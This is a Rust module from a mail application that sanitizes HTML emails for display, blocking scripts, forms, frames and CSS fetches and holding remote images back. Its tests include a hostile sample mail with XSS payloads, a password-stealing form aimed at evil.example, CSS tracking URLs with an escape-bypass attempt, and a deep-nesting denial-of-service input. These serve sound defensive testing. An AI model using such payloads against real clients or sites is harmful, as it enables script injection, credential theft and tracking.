//! A mail's layout, kept for display (capture/read-mails-as-sent).
//!
//! The HTML part is cleaned once, at copy time, with an allow-list
//! sanitizer (ammonia, html5ever underneath):
//! - no script, event handler, form, frame, object, embed, meta, base or
//!   link survives; `<title>` and `<script>` go with their content;
//! - `<style>` stays (a newsletter's layout lives there) and inline
//!   `style` too, but every `url(`, `@import` and `expression(` in them is
//!   neutralised, so CSS can fetch nothing;
//! - links keep `http`, `https`, `mailto` and `tel` only, open in a new
//!   tab and carry `rel="noopener noreferrer"`; relative URLs are dropped;
//! - **no image address is ever kept in the HTML.** An image embedded in
//!   the message stays `cid:<content-id>`; a remote one becomes
//!   `cid:devotion-remote-<n>`, its address kept apart in `remote`, so the
//!   screen cannot load it without the server, and the server only on
//!   the person's word.
//!
//! The screen shows the result in a frame without scripts; this cleaning
//! is the first wall, not the only one.

use std::borrow::Cow;
use std::collections::HashSet;
use std::sync::{Arc, LazyLock, Mutex};

use regex::Regex;

/// HTML characters kept per mail; a larger layout is not kept (the text
/// is still there).
pub(crate) const MAX_HTML_CHARS: usize = 1_000_000;
/// Remote images kept per mail; beyond, the image is dropped.
pub(crate) const MAX_REMOTE_IMAGES: usize = 100;
/// The `cid:` name a remote image takes in the stored HTML.
pub(crate) const REMOTE_PREFIX: &str = "devotion-remote-";

pub(crate) struct CleanHtml {
    pub html: String,
    /// Remote image addresses, in the order of their `cid:devotion-remote-<n>`.
    pub remote: Vec<String>,
    /// Content-ids the HTML refers to (lowercase, no angle brackets).
    pub cids: HashSet<String>,
}

/// A content-id as the HTML and the part headers both give it: no angle
/// brackets, lowercase.
pub(crate) fn normalize_cid(raw: &str) -> String {
    raw.trim()
        .trim_start_matches('<')
        .trim_end_matches('>')
        .trim()
        .to_ascii_lowercase()
}

// `url(…)` and `image-set(…)` become `none`; `@import` goes; any other
// `url(`, `image-set(` or `expression(` becomes invalid; backslashes go, so no CSS escape can
// spell `url(` again. The frame's policy forbids any fetch anyway: this
// is the second wall.
static CSS_URL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:url|(?:-webkit-)?image-set)\s*\((?:[^()]|\([^()]*\))*\)")
        .expect("static regex")
});
static CSS_IMPORT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)@import[^;]*;?").expect("static regex"));
static CSS_CALL: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:-webkit-)?image-set\s*\(|expression\s*\(|url\s*\(").expect("static regex")
});
static STYLE_BLOCK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?is)(<style>)(.*?)(</style>)").expect("static regex"));

/// CSS that names no address to fetch.
fn neutralize_css(css: &str) -> String {
    let css = css.replace('\\', "");
    let css = CSS_IMPORT.replace_all(&css, "");
    let css = CSS_URL.replace_all(&css, "none");
    CSS_CALL.replace_all(&css, "devotion-blocked(").into_owned()
}

#[derive(Default)]
struct Found {
    remote: Vec<String>,
    cids: HashSet<String>,
}

fn image_source(value: &str, found: &Mutex<Found>) -> Option<String> {
    let value = value.trim();
    let mut found = found.lock().unwrap_or_else(|e| e.into_inner());
    if let Some(cid) = value
        .get(..4)
        .filter(|s| s.eq_ignore_ascii_case("cid:"))
        .map(|_| &value[4..])
    {
        let cid = normalize_cid(cid);
        if cid.is_empty() || cid.starts_with(REMOTE_PREFIX) {
            return None;
        }
        found.cids.insert(cid.clone());
        return Some(format!("cid:{cid}"));
    }
    let lower = value.to_ascii_lowercase();
    if !(lower.starts_with("https://") || lower.starts_with("http://")) {
        return None;
    }
    let address = value.to_string();
    if found.remote.len() >= MAX_REMOTE_IMAGES {
        return None;
    }
    let n = found.remote.len();
    found.remote.push(address);
    Some(format!("cid:{REMOTE_PREFIX}{n}"))
}

fn builder(found: Arc<Mutex<Found>>) -> ammonia::Builder<'static> {
    let mut b = ammonia::Builder::default();
    b.add_tags(["style", "center", "font"])
        .rm_clean_content_tags(["style"])
        .add_clean_content_tags(["title"])
        .add_generic_attributes([
            "style", "class", "id", "align", "valign", "width", "height", "bgcolor", "color",
            "border", "dir",
        ])
        .add_tag_attributes(
            "img",
            [
                "src", "alt", "width", "height", "border", "hspace", "vspace",
            ],
        )
        .add_tag_attributes("table", ["cellpadding", "cellspacing", "summary"])
        .add_tag_attributes("td", ["colspan", "rowspan", "nowrap"])
        .add_tag_attributes("th", ["colspan", "rowspan", "nowrap", "scope"])
        .add_tag_attributes("font", ["face", "size"])
        .url_schemes(
            ["http", "https", "mailto", "tel", "cid"]
                .into_iter()
                .collect(),
        )
        .url_relative(ammonia::UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .set_tag_attribute_value("a", "target", "_blank")
        .attribute_filter(
            move |element, attribute, value| match (element, attribute) {
                ("img", "src") => image_source(value, &found).map(Cow::Owned),
                (_, "style") => Some(neutralize_css(value).into()),
                // A link to an embedded part means nothing outside the mail.
                ("a", "href") if value.trim().to_ascii_lowercase().starts_with("cid:") => None,
                _ => Some(value.into()),
            },
        );
    b
}

/// Elements opened at once, at most. The HTML parser slows down
/// quadratically with nesting: a hostile mail of a few hundred kilobytes
/// of `<div>` would hold the copy for minutes. No real mail comes close.
pub(crate) const MAX_DEPTH: usize = 1_000;

/// Whether the markup nests deeper than `MAX_DEPTH`, by a cheap count of
/// tags (void elements, self-closed tags and elements whose end tag is
/// optional are not counted, so sloppy markup does not trip it).
fn too_deep(raw: &str) -> bool {
    const UNCOUNTED: &[&str] = &[
        "br", "img", "hr", "meta", "link", "input", "wbr", "col", "area", "base", "source",
        "track", "param", "embed", "p", "li", "td", "th", "tr", "dt", "dd", "option", "tbody",
        "thead", "tfoot", "colgroup", "!doctype",
    ];
    let bytes = raw.as_bytes();
    let mut depth: usize = 0;
    let mut i = 0;
    while let Some(off) = bytes[i..].iter().position(|b| *b == b'<') {
        let start = i + off + 1;
        let close = bytes.get(start) == Some(&b'/');
        let name_start = if close { start + 1 } else { start };
        let name_len = bytes[name_start..]
            .iter()
            .take_while(|b| b.is_ascii_alphanumeric() || **b == b'!')
            .count();
        i = name_start + name_len;
        if name_len == 0 {
            continue;
        }
        let name = raw[name_start..name_start + name_len].to_ascii_lowercase();
        if UNCOUNTED.contains(&name.as_str()) {
            continue;
        }
        let end = bytes[i..].iter().position(|b| *b == b'>').map(|p| i + p);
        let self_closed = end.is_some_and(|e| e > 0 && bytes[e - 1] == b'/');
        if close {
            depth = depth.saturating_sub(1);
        } else if !self_closed {
            depth += 1;
            if depth > MAX_DEPTH {
                return true;
            }
        }
    }
    false
}

/// The cleaned layout of an HTML part, or `None` when there is nothing
/// to show, it nests too deep or it is too large to keep.
pub(crate) fn clean(raw: &str) -> Option<CleanHtml> {
    if raw.trim().is_empty() || too_deep(raw) {
        return None;
    }
    let found = Arc::new(Mutex::new(Found::default()));
    let html = builder(found.clone()).clean(raw).to_string();
    let html = STYLE_BLOCK
        .replace_all(&html, |c: &regex::Captures<'_>| {
            format!("{}{}{}", &c[1], neutralize_css(&c[2]), &c[3])
        })
        .into_owned();
    if html.trim().is_empty() || html.chars().count() > MAX_HTML_CHARS {
        return None;
    }
    let found = std::mem::take(&mut *found.lock().unwrap_or_else(|e| e.into_inner()));
    Some(CleanHtml {
        html,
        remote: found.remote,
        cids: found.cids,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_newsletter_keeps_its_layout_and_style_sheet() {
        let raw = r##"<!DOCTYPE html><html><head><meta charset="utf-8"><title>La matinale</title>
<style type="text/css">.col{width:600px} @media (max-width:600px){.col{width:100%!important}}</style></head>
<body bgcolor="#eee"><table width="600" class="col" cellpadding="0" align="center"><tr>
<td style="color:#c00;font-family:Georgia" valign="top"><h1>Bonjour</h1><font face="Arial" size="2">texte</font></td>
</tr></table></body></html>"##;
        let c = clean(raw).unwrap();
        assert!(c.html.contains("<style>"), "{}", c.html);
        assert!(c.html.contains("@media (max-width:600px)"), "{}", c.html);
        assert!(c.html.contains(r#"class="col""#), "{}", c.html);
        assert!(
            c.html
                .contains(r##"style="color:#c00;font-family:Georgia""##),
            "{}",
            c.html
        );
        assert!(
            c.html.contains(r#"<font face="Arial" size="2">"#),
            "{}",
            c.html
        );
        assert!(c.html.contains("<h1>Bonjour</h1>"), "{}", c.html);
        assert!(
            !c.html.contains("La matinale"),
            "the title is not body text: {}",
            c.html
        );
        assert!(!c.html.contains("<meta"), "{}", c.html);
    }

    #[test]
    fn a_hostile_mail_keeps_nothing_that_runs_or_fetches() {
        let raw = r#"<meta http-equiv="refresh" content="0;url=https://evil.example/">
<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css">
<script>alert(1)</script><img src="x" onerror="alert(2)">
<a href="javascript:alert(3)">clic</a><a href="https://ok.example/p" onclick="alert(4)">ok</a>
<form action="https://evil.example/steal"><input name="password"><button>Envoyer</button></form>
<iframe src="https://evil.example/"></iframe><object data="x.swf"></object><embed src="x.swf">
<svg><script>alert(5)</script><a xlink:href="javascript:alert(6)"><text>svg</text></a></svg>
<div style="background:url(https://evil.example/t.gif);color:red">fond</div>
<p style="background:\75 rl(https://esc.example/e.gif)">echappe</p>
<style>@import url(https://evil.example/x.css); body{background-image:URL( 'https://evil.example/b.gif' )}
.a{background:image-set("https://evil.example/s.png" 1x)}</style>
<a href="/relative">relatif</a>"#;
        let c = clean(raw).unwrap();
        let h = c.html.to_ascii_lowercase();
        for banned in [
            "<script",
            "onerror",
            "onclick",
            "javascript:",
            "<form",
            "<input",
            "<iframe",
            "<object",
            "<embed",
            "<meta",
            "<base",
            "<link",
            "alert(",
            "evil.example",
            "url(",
            "@import",
            "/relative",
            "image-set(",
            "\\",
        ] {
            assert!(!h.contains(banned), "{banned} survived: {}", c.html);
        }
        assert!(h.contains(r#"href="https://ok.example/p""#), "{}", c.html);
        assert!(
            h.contains(r#"target="_blank""#) && h.contains("noopener noreferrer"),
            "{}",
            c.html
        );
        assert!(
            c.html.contains("fond") && c.html.contains("clic"),
            "{}",
            c.html
        );
        assert!(c.remote.is_empty(), "{:?}", c.remote);
    }

    #[test]
    fn image_addresses_never_stay_in_the_html() {
        let raw = r#"<img src="https://img.example/a.png?u=1&amp;v=2" alt="A">
<img src="http://cdn.example/b.png"><img src="CID:<Logo@Corp>"><img src="data:image/png;base64,AAAA">
<img src="cid:devotion-remote-9"><img srcset="https://img.example/c.png 2x">"#;
        let c = clean(raw).unwrap();
        assert_eq!(
            c.remote,
            vec![
                "https://img.example/a.png?u=1&v=2",
                "http://cdn.example/b.png"
            ]
        );
        assert_eq!(c.cids, HashSet::from(["logo@corp".to_string()]));
        assert!(
            c.html.contains(r#"src="cid:devotion-remote-0""#),
            "{}",
            c.html
        );
        assert!(
            c.html.contains(r#"src="cid:devotion-remote-1""#),
            "{}",
            c.html
        );
        assert!(c.html.contains(r#"src="cid:logo@corp""#), "{}", c.html);
        for banned in [
            "img.example",
            "cdn.example",
            "data:",
            "srcset",
            "devotion-remote-9",
        ] {
            assert!(!c.html.contains(banned), "{banned}: {}", c.html);
        }
    }

    #[test]
    fn remote_images_are_capped() {
        let raw: String = (0..MAX_REMOTE_IMAGES + 5)
            .map(|i| format!(r#"<img src="https://img.example/{i}.png">"#))
            .collect();
        let c = clean(&raw).unwrap();
        assert_eq!(c.remote.len(), MAX_REMOTE_IMAGES);
        assert_eq!(c.html.matches("<img").count(), MAX_REMOTE_IMAGES + 5);
        assert_eq!(c.html.matches("src=").count(), MAX_REMOTE_IMAGES);
    }

    /// A hostile server must neither crash nor hold the copy: deep
    /// nesting is refused before parsing, on an ordinary task stack.
    #[test]
    fn deep_nesting_is_refused_at_once_and_ordinary_nesting_kept() {
        let handle = std::thread::Builder::new()
            .stack_size(256 * 1024)
            .spawn(|| {
                let started = std::time::Instant::now();
                let deep = format!(
                    "{}x{}",
                    "<div><span>".repeat(50_000),
                    "</span></div>".repeat(50_000)
                );
                let refused = clean(&deep).is_none();
                let ordinary = format!("{}x{}", "<div>".repeat(400), "</div>".repeat(400));
                let kept = clean(&ordinary).is_some();
                (refused, kept, started.elapsed())
            })
            .unwrap();
        let (refused, kept, took) = handle.join().unwrap();
        assert!(refused && kept);
        assert!(took < std::time::Duration::from_secs(5), "{took:?}");
    }

    #[test]
    fn sloppy_markup_is_not_mistaken_for_deep_nesting() {
        let raw: String = (0..3_000)
            .map(|i| format!("<p>ligne {i}<br><li>point<td>cellule"))
            .collect();
        assert!(!too_deep(&raw));
        assert!(clean(&raw).is_some());
    }

    /// A large real-looking newsletter is cleaned quickly.
    #[test]
    fn a_wide_newsletter_is_cleaned_quickly() {
        let row = r#"<tr><td class="col" style="padding:8px"><a href="https://shop.example/p?id=1">Produit</a><img src="https://img.example/p.png" width="120"></td></tr>"#;
        let raw = format!("<table>{}</table>", row.repeat(2_500));
        let started = std::time::Instant::now();
        let c = clean(&raw).unwrap();
        assert_eq!(c.remote.len(), MAX_REMOTE_IMAGES);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "{:?}",
            started.elapsed()
        );
    }

    #[test]
    fn empty_or_huge_layouts_are_not_kept() {
        assert!(clean("   ").is_none());
        let huge = format!("<p>{}</p>", "a".repeat(MAX_HTML_CHARS + 1));
        assert!(clean(&huge).is_none());
    }
}
